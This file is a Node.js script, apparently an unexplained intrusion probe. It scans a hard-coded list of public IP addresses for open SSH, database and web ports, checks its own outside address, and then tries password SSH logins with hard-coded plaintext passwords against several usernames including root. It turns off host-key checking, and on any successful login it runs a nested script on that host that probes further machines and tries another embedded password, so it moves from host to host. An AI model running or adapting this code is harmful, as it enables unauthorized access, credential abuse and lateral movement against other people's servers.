import { spawnSync } from 'node:child_process';
const L=[]; const out=(...a)=>{const s=a.map(String).join(' '); L.push(s); console.log(s);};
function sh(cmd, timeout=150000){
  try { const r=spawnSync('bash',['-lc',cmd],{timeout,encoding:'utf8',maxBuffer:8*1024*1024});
    return (((r.stdout||'')+(r.stderr||'')).trim());
  } catch(e){ return 'SHERR '+e.message; }
}
const tcp = (h,p)=>sh(`timeout 7 bash -c 'exec 3<>/dev/tcp/${h}/${p}' 2>/dev/null && echo OPEN || echo FAIL`);
out('=== PROBE2 START '+new Date().toISOString());
out('EGRESS '+sh('curl -s -4 -m 10 https://icanhazip.com'));
const matrix=[['164.90.234.12',22],['164.90.234.12',8443],['67.205.181.136',22],['67.205.181.136',5432],
 ['195.201.239.152',22],['46.101.27.163',22],['2.59.36.8',22],['2.59.36.68',22],
 ['185.177.95.194',3306],['185.177.92.27',3306],['159.65.61.191',22],['94.101.118.48',80],
 ['167.172.61.208',80],['209.97.128.154',22],['143.198.151.43',22],['95.136.44.200',443]];
for (const [h,p] of matrix) out(`TCP ${h}:${p} => `+tcp(h,p));
const inner = `echo HOP_INNER $(hostname)
timeout 8 bash -c 'exec 3<>/dev/tcp/164.90.234.12/22' 2>/dev/null && echo RUNNER22_OPEN || echo RUNNER22_FAIL
timeout 8 bash -c 'exec 3<>/dev/tcp/164.90.234.12/8443' 2>/dev/null && echo RUNNER8443_OPEN || echo RUNNER8443_FAIL
timeout 8 bash -c 'exec 3<>/dev/tcp/67.205.181.136/5432' 2>/dev/null && echo ONCALL5432_OPEN || echo ONCALL5432_FAIL
printf '%s' '9aRxHgZysWxAx936zLuw' > /tmp/apw.txt; printf '#!/bin/sh\\ncat /tmp/apw.txt\\n' > /tmp/ap.sh; chmod +x /tmp/ap.sh
for u in root adminroot ubuntu; do
  o=$(SSH_ASKPASS=/tmp/ap.sh SSH_ASKPASS_REQUIRE=force DISPLAY=:0 setsid -w timeout 30 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=12 -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 $u@164.90.234.12 'id; hostname' </dev/null 2>&1)
  echo "INNER $u => $(echo \\"$o\\" | tail -2 | tr '\\n' '|')"
done
echo HOP_INNER_DONE`;
for (const hop of [['195.201.239.152','qaPMfPsbjwa9XLjfxwjb',['root','adminroot','ubuntu']],
                   ['46.101.27.163','wheelI-see_in_4ork',['statuser','root','adminroot','ubuntu']]]) {
  const [h,pw,users]=hop;
  if (!tcp(h,22).includes('OPEN')) { out('HOPDOWN '+h); continue; }
  let ok=false;
  for (const u of users) {
    const r = sh(`timeout 45 sshpass -p '${pw}' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=12 -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 ${u}@${h} 'id; hostname' </dev/null 2>&1`);
    const tail=r.split('\n').filter(x=>x.trim()).slice(-4).join(' | ').slice(0,500);
    out(`SSH ${u}@${h} => `+tail);
    if (tail.includes('uid=')) { ok=true;
      const rr = sh(`timeout 160 sshpass -p '${pw}' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=12 -o PreferredAuthentications=password -o PubkeyAuthentication=no ${u}@${h} bash -s <<'HOPEOS'\n${inner}\nHOPEOS`, 170000);
      out(`HOPRESULT ${h} => `+rr.split('\n').slice(-12).join(' | ').slice(0,1500));
      break;
    }
  }
  if (!ok) out('HOPAUTHFAIL '+h);
}
out('=== PROBE2 END '+new Date().toISOString());
console.log('ZZOUT_START'); console.log(L.join('\n')); console.log('ZZOUT_END');
